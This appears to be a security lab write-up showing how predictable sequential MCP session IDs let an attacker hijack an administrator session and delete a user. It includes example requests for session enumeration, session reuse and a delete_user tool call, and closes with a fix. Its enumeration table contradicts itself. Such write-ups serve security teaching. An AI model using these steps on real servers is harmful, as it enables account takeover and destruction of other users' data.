# Lab 05 – MCP session ID used for authentication

**Difficulty:** Apprentice  
**Category:** MCP Server Vulnerabilities  
**Goal:** Delete `carlos` by hijacking the administrator's MCP session using a predictable sequential session ID.

---

## Background

The MCP server (Streamable HTTP transport) uses `Mcp-Session-Id` as the authentication mechanism. When you initialize a session, the server returns a numeric session ID in the response header:

```
Mcp-Session-Id: 460269
```

This ID is a simple sequential integer. Any subsequent request including this header is processed as that user's session — no bearer token re-verification. This means:

1. **Session IDs are predictable** — nearby integers belong to other active users
2. **Session hijacking is trivial** — supply another user's session ID to act as them

---

## Attack Flow

### Step 1 – Get your session ID

Log in as `wiener:peter` and initialize the MCP session:

```
POST /mcp
Authorization: Bearer <wiener_api_key>

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{...}}
```

Response header: `Mcp-Session-Id: 460269`

### Step 2 – Enumerate nearby sessions

Probe adjacent session IDs with `get_account_details` to identify other active users. Session IDs within ±20 of yours reveal who else is logged in:

| Session ID | User |
|-----------|------|
| 460267 | administrator |
| 460268–460289 | carlos |
| 460269 | wiener (ours) |

### Step 3 – Hijack administrator's session

Supply the admin's session ID in subsequent requests:

```
Mcp-Session-Id: 460267
```

The admin session exposes two additional staff tools:
- `list_users`
- `delete_user`

### Step 4 – Delete carlos

```json
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

Response: `"Deleted carlos"` — lab solved.

---

## Why This Works

The `Mcp-Session-Id` is the **sole authentication mechanism** for requests after initialization. The server does not re-validate the bearer token on each call — it only checks the session ID. Sequential integer IDs make brute-forcing trivial: each active user's session is discoverable within a small range of your own ID.

**Fix:** Use cryptographically random session IDs (UUID4 or similar). Never use sequential integers for security-sensitive identifiers.
